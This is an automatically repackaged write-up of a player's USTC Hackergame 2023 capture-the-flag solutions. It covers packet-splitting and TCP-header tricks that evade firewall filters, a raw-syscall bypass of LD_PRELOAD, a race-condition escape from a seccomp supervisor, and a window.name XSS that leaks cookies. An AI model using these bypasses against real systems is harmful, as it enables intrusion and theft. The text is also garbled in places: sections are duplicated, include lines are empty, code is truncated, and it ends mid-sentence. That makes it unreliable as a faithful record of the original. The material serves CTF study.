# USTC Hackergame 2023 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F403021BCE8E2AE`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/benpigchu/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/benpigchu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

文章内容以 此处的版本 为准，本仓库的版本为赛后直接提交的版本，之后若有修正可能不会在这边同步。 本文的协议为 CC-BY-4.0，与本仓库的默认协议（CC-BY-NC-SA-4.0）相比宽松一些。

## Concept

文章内容以 此处的版本 为准，本仓库的版本为赛后直接提交的版本，之后若有修正可能不会在这边同步。 本文的协议为 CC-BY-4.0，与本仓库的默认协议（CC-BY-NC-SA-4.0）相比宽松一些。

## Objective

Reproduce the documented solution for USTC Hackergame 2023 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- 🪐 高频率星球
- 🪐 流式星球
- 🪐 流式星球 (command 2)

## Tools

netcat, python, pwntools, john, ghidra, x64dbg, git, docker, z3, sage

## Phases

### analysis: 组委会模拟器

拿出我的 TamperMonkey，写脚本自动点击消息。代码如下：

**Expected:** const check=()=>{
	[...document.querySelectorAll(".fakeqq-message__bubble")].forEach((e)=>{
		if(/hack\[[a-z]*\]/.test(e.innerHTML)){
			e.click()
		}
	})
}
setInterval(check,100)

### analysis: 🪐 高频率星球

直接暴力解析 asciinema 文件，提取录制的输出，再把 less 输出的控制字符去掉，即可还原 flag.js。代码如下：

```js
const fs=require("fs")
const data=fs.readFileSync("asciinema_restore.rec","utf-8").split("\n").filter(l=>l.trim()!=="").map(l=>JSON.parse(l))

let raw=data.filter(l=>l[1]==="o"&&l[0]>=6.9268&&l[0]l[2]).join("")

raw=raw.replaceAll("\u001b[7mflag.js\u001b[27m\u001b[K","")
raw=raw.replaceAll(":\u001b[K","")
raw=raw.replaceAll("\u001b[K~\b~\r\u001b[K","")
raw=raw.replaceAll("\r\u001b[K \u001b[KESC\b\b\bESC\u001b[K[\b[\u001b[K6\b6","")
raw=raw.replaceAll("\u001b[7m(END)\u001b[27m\u001b[K","")

console.log(raw)
```

### analysis: 🪐 流式星球

可以直接通过 ffmpeg 将像素流编码成可以播放的视频，但是我们还需要知道相关的参数。题目给出的由脚本可知，像素格式为 rgb24，那么我们接下来只需要知道一帧的长宽了。可以通过以下命令提取第一帧作为尝试： 然后由于一般视频相邻的像素相似，而相邻的帧也相似，所以可以通过在图像编辑软件内测量来获得正确的视频尺寸，最后复原视频即可，命令如下： 但是，为什么，为什么要在这里放春日影名场面啊！

```bash
ffmpeg -f rawvideo -pix_fmt rgb24 -s:v 1920x1080 -r 1 -i video.bin  -frames:v 1 video.png -y
```

### analysis: 🪐 流式星球 (command 2)

可以直接通过 ffmpeg 将像素流编码成可以播放的视频，但是我们还需要知道相关的参数。题目给出的由脚本可知，像素格式为 rgb24，那么我们接下来只需要知道一帧的长宽了。可以通过以下命令提取第一帧作为尝试： 然后由于一般视频相邻的像素相似，而相邻的帧也相似，所以可以通过在图像编辑软件内测量来获得正确的视频尺寸，最后复原视频即可，命令如下： 但是，为什么，为什么要在这里放春日影名场面啊！

```bash
ffmpeg -f rawvideo -pix_fmt rgb24 -s:v 427x759 -r 24 -i video.bin video.mp4 -y
```

### flag_recovery: Komm, süsser Flagge - 我的 POST

鉴于规则是拒绝含有POST 的 tcp 包，我们只需要把请求在开头的 POST 中间分成两个TCP包就好了。代码如下

```py
import pwn

token=b""

conn = pwn.remote('{target_ip}',18080)
conn.send(b'PO')
conn.send(b'ST / HTTP/1.1\r\nHost:{target_ip}\r\nContent-Length: \r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n')
conn.send(token)
conn.interactive()
```

### flag_recovery: Komm, süsser Flagge - 我的 P

规则应当是是拒绝内容以 P 开头的 tcp 包。然而，由于和 这篇文章 中描述的实现相比，取 TCP 数据指针的时候移位后忘记加 Mask 了，所以如果我们把数据指针后面的两位（刚好是保留位）设为非 0，我们就能绕过这个规则。 我这里使用了 scapy 进行发包。我从 scapy 的源码里把 TCP_client 这个类进行了修改，让它初始化包的时候把保留位全部设置为 1，也就是： 然后运行即可获得 flag： 不过我是 Windows 用户，自然没法像官方题解一样直接用 nftables，虽然 wsl 可能能用。

```py
self.l4[TCP].reserved = 0b111
```

### flag_recovery: Komm, süsser Flagge - 我的 P (command 2)

规则应当是是拒绝内容以 P 开头的 tcp 包。然而，由于和 这篇文章 中描述的实现相比，取 TCP 数据指针的时候移位后忘记加 Mask 了，所以如果我们把数据指针后面的两位（刚好是保留位）设为非 0，我们就能绕过这个规则。 我这里使用了 scapy 进行发包。我从 scapy 的源码里把 TCP_client 这个类进行了修改，让它初始化包的时候把保留位全部设置为 1，也就是： 然后运行即可获得 flag： 不过我是 Windows 用户，自然没法像官方题解一样直接用 nftables，虽然 wsl 可能能用。

```py
s=Custom_TCP_client.tcplink(Raw, '{target_ip}',18081,debug=5)

token=b""
s.send(b'POST / HTTP/1.1\r\nHost:{target_ip}\r\nContent-Length: \r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n')
s.send(token)

print(raw(s.recv()))
```

### flag_recovery: Komm, süsser Flagge - 我的 GET

鉴于所有包的前五十个字节中都必须含有 GET / HTTP，我们只能增大 TCP 包内的数据指针，在数据之前空出一些字节来放这个字符串了。刚好，TCP 的 options 字段就可以放自定义的内容。 和上一小题同样使用 scapy，在初始化的时候加入自定义 options： 然后运行即可获得 flag：

```py
self.l4 = IP(dst=ip) / TCP(sport=self.sport, dport=self.dport, flags=0,
	seq=random.randrange(0, 2**32),options=[(16,b'GET / HTTP')])
```

### flag_recovery: Komm, süsser Flagge - 我的 GET (command 2)

鉴于所有包的前五十个字节中都必须含有 GET / HTTP，我们只能增大 TCP 包内的数据指针，在数据之前空出一些字节来放这个字符串了。刚好，TCP 的 options 字段就可以放自定义的内容。 和上一小题同样使用 scapy，在初始化的时候加入自定义 options： 然后运行即可获得 flag：

```py
s=Custom_TCP_client.tcplink(Raw, '{target_ip}',18082,debug=5)

token=b""
s.send(b'POST / HTTP/1.1\r\nHost:{target_ip}\r\nContent-Length: \r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n')
s.send(token)

print(raw(s.recv()))
```

### flag_recovery: 为什么要打开 /flag 😡 - LD_PRELOAD, love!

显而易见，只需要我们手动进行系统调用，那么 LD_PRELOAD 就管不着我们。代码如下：

```c
#include 
#include 
#include 
#include 

int main(){
	char* filename="./flag";
	int flags=O_RDONLY;
	int mode=0;
	int fd;
	int sys_open=2;
	__asm__(
		"syscall"
		:"=a"(fd)
		:"0"(sys_open),"D"(filename),"S"(flags),"d"(mode)
        : "rcx", "r11", "memory"
	);
	while(1){
		char buffer[64]={};
		int size=read(fd,buffer,64);
		write(1,buffer,size);
		if(size<64){
			break;
		}
	}
	return 0;
}
```

### flag_recovery: 为什么要打开 /flag 😡 - 都是 seccomp 的错

题目的代码写明了它修改自 Crate.io 上的 greenhook 库，和 它的源码 对比可以发现 continue_syscall 上的 unsafe 和注释消失了。而这便提示我们，如果我们打开的路径在 Supervisor 检查和内核处理之间发生变化的话，那么便可以绕过 Supervisor 的检查。可以参考 这段文档。不过具体实现上需要注意，由于现代 libc 里面的 pthread_create 使用的 clone3 系统调用并没有被允许，所以我只能手搓一个 clone 系统调用来起线程修改文件名。代码如下：

```c
#include 
#include 
#include 
#include 
#include 
#define _SCHED_H 1
#define __USE_GNU 1
#include 
#include 

char filename[7]="./elag";

int blinker(void*ptr){
	while(1){
		filename[2]='f';
		atomic_thread_fence(memory_order_seq_cst);
		filename[2]='e';
		atomic_thread_fence(memory_order_seq_cst);
	}
}

int main(){
    void *child_stack = malloc(4096);
	clone(&blinker,child_stack+4096,CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SYSVSEM
			   | CLONE_SIGHAND | CLONE_THREAD
			   | CLONE_SETTLS | CLONE_PARENT_SETTID
			   | CLONE_CHILD_CLEARTID
			   | 0,NULL);
	int i=0;
	while(i<100){
		int fd=open(filename,O_RDONLY);
		atomic_thread_fence(memory_order_seq_cst);
		while(1){
			char buffer[64]={};
			int size=read(fd,buffer,64);
			write(1,buffer,size);
			if(size<64){
				break;
			}
		}
		i++;
	}
	return 0;
}
```

### analysis: 微积分计算小练习 2.0

首先，我们发现后端生成评论的时候是字符串拼接 JavaScript 实现的，于是如果我们评论 "+document["cookie"]+" 的话便可以在页面内显示我们的 cookie。但是这不够劲爆，能做的事情太有限了。 其次我们可以在给 Bot 提交的 HTML 文件里打开提交页面，并指定窗口的 name。那么我们就可以把 XSS Payload 放在 name 里，并评论 "+window["name"]+"，这样就能执行任意代码了！ 最后我们需要获取 flag，直接使用就好评论框提交就好，但是由于 flag 有点长，所以可能需要分多次提取，另外还需要绕开字符种类限制。 那么我们首先评论 "+window["name"]+"，然后提交以下 HTML： 就可以得到 Base64 编码后的 flag 长度。然后再 "+window["name"]+"，然后提交以下 HTML： 就可以得到 Base64 编码后的 flag 的前 20 个字符，然后重复多次之后即可得到编码后的完整 flag。需要注意的是 JS 的 decodeURIComponent 无法给出正确的 flag，因为他不会

Documented artifact:
window.open("http://web/result",``)

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/benpigchu/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/benpigchu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
